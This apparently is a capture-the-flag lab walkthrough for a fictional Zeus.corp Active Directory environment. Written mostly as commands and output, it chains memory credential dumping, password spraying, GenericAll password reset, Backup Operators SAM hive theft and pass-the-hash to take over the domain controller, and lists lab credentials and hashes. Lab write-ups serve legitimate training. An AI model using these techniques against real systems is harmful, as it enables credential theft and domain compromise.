
Here are concise notes for the Zeus Challenge Lab:

---

## Zeus.corp AD Lab — 192.168.220.158-160

**Hosts**

- .158 → DC01 (Domain Controller)
- .159 → CLIENT01
- .160 → CLIENT02

**Creds chain:** `Eric.Wallows:EricLikesRunning800` → lsassy → `o.foller:EarlyMorningFootball777` → docx → `z.thomas:^1+>pdRLwyct]j,CYmyi` → GenericAll → `d.chambers:1q2w3e4r` → SAM dump → `Administrator NTLM:650836aac5e819c6afb991606f63f5c3`

---

## CLIENT01 (.159)

**Access**

- `evil-winrm -i .159 -u Eric.Wallows -p EricLikesRunning800` → Local Admin

**Post-Exploitation**

```bash
# Dump creds from memory
nxc smb .159 -u Eric.Wallows -p EricLikesRunning800 -M lsassy
→ o.foller:EarlyMorningFootball777

# Dump local SAM
impacket-secretsdump Eric.Wallows:EricLikesRunning800@.159
→ Administrator NTLM: a1fcb4118dfcbf52a53d6299aab57055

# SQL creds found in C:\SQL\connection.sql
→ db_user:Password123!
```

---

## CLIENT02 (.160)

**Lateral Movement**

```bash
# Spray all creds across all hosts
nxc smb .158-160 -u users.txt -p password.txt --continue-on-success
→ o.foller:EarlyMorningFootball777 (Pwn3d! on CLIENT02)

impacket-wmiexec o.foller:EarlyMorningFootball777@.160 -dc-ip .158
→ Local Admin shell
```

**Post-Exploitation**

- `C:\users\z.thomas\Downloads\Onboarding Document.docx` → `z.thomas:^1+>pdRLwyct]j,CYmyi`
- SharpHound → BloodHound: `z.thomas` has **GenericAll** on `d.chambers`, who is in **Backup Operators**

---

## DC01 (.158)

**Lateral Movement**

```bash
nxc winrm .158 -u z.thomas -p '^1+>pdRLwyct]j,CYmyi'  # Pwn3d!
evil-winrm -i .158 -u z.thomas -p '^1+>pdRLwyct]j,CYmyi'
```

**PrivEsc — GenericAll → Backup Operators → SAM dump**

```bash
# Force reset d.chambers password (GenericAll)
net user d.chambers 1q2w3e4r /domain

# Login as d.chambers (Backup Operators = can read SAM/SYSTEM)
evil-winrm -i .158 -u d.chambers -p 1q2w3e4r

# Save and download registry hives
reg.exe save hklm\sam sam
reg.exe save hklm\system system
download sam && download system

# Dump hashes offline
impacket-secretsdump -sam sam -system system local
→ Administrator NTLM: 650836aac5e819c6afb991606f63f5c3

# Pass the hash to DC
evil-winrm -i .158 -u administrator -H 650836aac5e819c6afb991606f63f5c3
```

---

## Key Techniques Summary

| Technique              | Tool                          | Purpose                   |
| ---------------------- | ----------------------------- | ------------------------- |
| WinRM access           | evil-winrm                    | Initial & lateral access  |
| Memory credential dump | nxc lsassy                    | Get o.foller creds        |
| SAM dump (remote)      | impacket-secretsdump          | Local admin hash          |
| Password spray         | nxc smb --continue-on-success | Find valid creds per host |
| WMI exec               | impacket-wmiexec              | Shell without WinRM       |
| AD enumeration         | SharpHound + BloodHound       | Find GenericAll path      |
| GenericAll abuse       | net user /domain              | Force password reset      |
| Backup Operators abuse | reg save + secretsdump        | Dump DC SAM offline       |
| Pass the Hash          | evil-winrm -H                 | Auth with NTLM hash       |